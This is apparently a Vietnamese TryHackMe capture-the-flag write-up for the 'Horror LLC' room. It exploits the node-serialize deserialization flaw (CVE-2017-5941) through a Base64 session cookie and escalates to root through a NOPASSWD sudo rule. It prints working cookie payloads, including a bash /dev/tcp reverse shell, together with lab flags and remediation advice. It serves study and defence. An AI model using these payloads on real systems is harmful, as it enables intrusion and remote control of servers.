# 👻 Horror LLC — TryHackMe Write-up

> **Chủ đề:** Node.js `node-serialize` Deserialization RCE (CVE-2017-5941) · Sudo Privilege Escalation
> **Độ khó:** Medium
> **Nền tảng:** [TryHackMe](https://tryhackme.com/)
> **Tác giả write-up:** wduwdu
> **Ngày:** 20/12/2026

---

## 📌 Tóm tắt (TL;DR)

App **Horror LLC** (Built with **Node.js**) lưu email người dùng vào cookie **`session`** dưới dạng **Base64 của JSON**, rồi **`unserialize()`** (thư viện `node-serialize`) ở server → dính **CVE-2017-5941** (deserialization RCE).

Nhồi một **IIFE** vào giá trị object bằng marker `_$$ND_FUNC$$_` → code chạy ngay khi deserialize → **RCE** → reverse shell (user `dylan`) → **user flag**. `sudo -l` cho thấy **NOPASSWD: ALL** → `sudo su` → **root flag**.

```json
{"email":"_$$ND_FUNC$$_function(){ require('child_process').exec('bash -c \"bash -i >& /dev/tcp/<IP>/<PORT> 0>&1\"'); }()"}
```

| Flag | Giá trị |
|------|---------|
| user (`/home/dylan/user.txt`) | `0ba48780dee9f5677a4461f588af217c` |
| root (`/root/root.txt`) | `2cd5a9fd3a0024bfa98d01d69241760e` |

---

## 🗺️ Mục lục

1. [Reconnaissance](#1--reconnaissance)
2. [Cơ chế cookie session](#2--cơ-chế-cookie-session)
3. [Giải mã cookie](#3--giải-mã-cookie)
4. [Nghiên cứu lỗ hổng — CVE-2017-5941](#4--nghiên-cứu-lỗ-hổng--cve-2017-5941)
5. [Khai thác RCE & Reverse shell](#5--khai-thác-rce--reverse-shell)
6. [User flag](#6--user-flag)
7. [Privilege Escalation → Root flag](#7--privilege-escalation--root-flag)
8. [Bài học & Cách phòng chống](#8--bài-học--cách-phòng-chống)

---

## 1. 🔍 Reconnaissance

`nmap` chỉ thấy **web server ở port 80**; `dirsearch` không ra endpoint nào. Trang chủ là **Horror LLC**, ghi rõ **"Built with Nodejs"**, có một ô điền **email** để nhận cập nhật:

![Horror LLC landing](images/horror-01-landing.png)

→ Biết backend là **Node.js** là manh mối quan trọng cho hướng khai thác.

---

## 2. 🍪 Cơ chế cookie session

**View Page Source** thấy đoạn JS xử lý nút đăng ký:

```javascript
document.getElementById("signup").addEventListener("click", function() {
    var date = new Date();
    date.setTime(date.getTime()+(-1*24*60*60*1000));   // thời điểm trong quá khứ
    var expires = "; expires="+date.toGMTString();
    document.cookie = "session=foobar"+expires+"; path=/";   // xoá cookie session cũ
    const Http = new XMLHttpRequest();
    const url = window.location.href + "?email=" + document.getElementById("fname").value;
    Http.open("POST", url);
    Http.send();
    setTimeout(function(){ window.location.reload(); }, 500);
});
```

**Workflow:** đặt `session` với `expires` trong quá khứ để **xoá cookie hiện tại**, rồi POST `?email=<giá trị>`. Khi reload, server set lại cookie `session` **mới dựa trên email ta nhập**.

Bắt request bằng Burp sau khi gửi email `aaa`:

![Burp history](images/horror-02-burp-history.png)

→ Request `/` tự động mang cookie `session=` một chuỗi **Base64**.

---

## 3. 🔓 Giải mã cookie

Decode Base64 giá trị cookie `session` (Burp Inspector / CyberChef):

![Cookie decode](images/horror-03-cookie-decode.png)

```json
{"email":"emailacuanh"}
```

→ Cookie chính là **JSON chứa email ta nhập**, chỉ Base64 encode. Nghĩa là server **deserialize JSON này**. Email hoàn toàn do ta kiểm soát → nếu server dùng thư viện deserialize không an toàn, ta có thể inject.

---

## 4. 📚 Nghiên cứu lỗ hổng — CVE-2017-5941

Search "node.js decode cookie vulnerability" → dẫn tới lỗi **deserialization của `node-serialize`** — **CVE-2017-5941** (bài Exploit-DB "Exploiting Node.js deserialization bug for RCE"):

![Google CVE](images/horror-04-google-cve.png)

Cơ chế: khi `unserialize()` gặp marker **`_$$ND_FUNC$$_`**, nó khôi phục chuỗi thành **function**. Nếu ta khai báo function dạng **IIFE** (Immediately Invoked Function Expression) — thêm `()` ở cuối — thì **hàm chạy ngay** lúc deserialize:

![serialize example](images/horror-05-serialize-example.png)

Minh hoạ IIFE: thêm `()` để hàm tự gọi ngay khi được định nghĩa:

![IIFE demo](images/horror-06-iife.png)

```javascript
(function wduwdu(){ console.log("wduwdu") }())   // chạy ngay, in ra "wduwdu"
```

---

## 5. 💥 Khai thác RCE & Reverse shell

### Bước test

Thử payload chạy `ls /` (dạng JSON, rồi Base64 encode bằng CyberChef, nhét vào cookie `session`):

```json
{"email":"_$$ND_FUNC$$_function(){ require('child_process').exec('ls /', function(error, stdout, stderr){ console.log(stdout) }); }()"}
```

Trang render **`undefined`** → **payload đã thực thi** (kết quả `undefined` do cách trả về, không phải lỗi).

> 💡 Nếu trang vẫn trả về **`Guest`** nghĩa là payload **chưa chạy** → kiểm tra lại cú pháp/marker/IIFE.

### Reverse shell

Mở listener trên máy attack (`nc -lvnp <PORT>`), rồi gửi payload reverse shell (JSON → Base64 → cookie `session`):

```json
{"email":"_$$ND_FUNC$$_function(){ require('child_process').exec('bash -c \"bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1\"'); }()"}
```

![RCE payload](images/horror-07-rce-payload.png)

Nhận được shell. Ổn định:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

---

## 6. 🚩 User flag

```bash
cat /home/dylan/user.txt
```

![User flag + sudo -l](images/horror-08-user-sudo.png)

```text
0ba48780dee9f5677a4461f588af217c
```

---

## 7. ⬆️ Privilege Escalation → Root flag

Kiểm tra quyền sudo:

```bash
sudo -l
```

```text
User ubuntu may run the following commands on ip-10-48-138-230:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
```

→ Chạy **bất kỳ lệnh nào với sudo, không cần mật khẩu**. Lên root ngay:

```bash
sudo su root
# id → uid=0(root)
find / -name "root.txt"   # /root/root.txt
cat /root/root.txt
```

![Root flag](images/horror-09-root.png)

```text
2cd5a9fd3a0024bfa98d01d69241760e
```

> 🎉 Hoàn thành: node-serialize deserialization RCE (CVE-2017-5941) qua cookie `session` → shell user `dylan` → `sudo` NOPASSWD → root.

---

## 8. 🛡️ Bài học & Cách phòng chống

### Về kỹ thuật khai thác
- Cookie/param là **Base64 của JSON** → nghi server **deserialize**. Backend Node.js + `node-serialize` = **CVE-2017-5941**.
- Payload: marker **`_$$ND_FUNC$$_`** + function, thêm **`()`** (IIFE) để chạy ngay khi deserialize.
- Phân biệt kết quả: `undefined` = payload chạy; `Guest` (giá trị mặc định) = payload chưa chạy.
- Sau khi có shell: **`sudo -l`** là bước privesc đầu tiên — `NOPASSWD: ALL` là chiến thắng tức thì.

### Về phía phòng thủ (Remediation)
- **Không dùng `node-serialize` / `unserialize()`** trên dữ liệu không tin cậy. Dùng `JSON.parse()` (không khôi phục function).
- Không tin cookie/dữ liệu client cho state nhạy cảm; **ký (HMAC)** và validate server-side.
- Cấu hình `sudo` theo **least privilege** — không bao giờ `NOPASSWD: ALL` cho user ứng dụng.

---

<div align="center">

**— Hết write-up —**

*Made with ☕ by wduwdu*

</div>
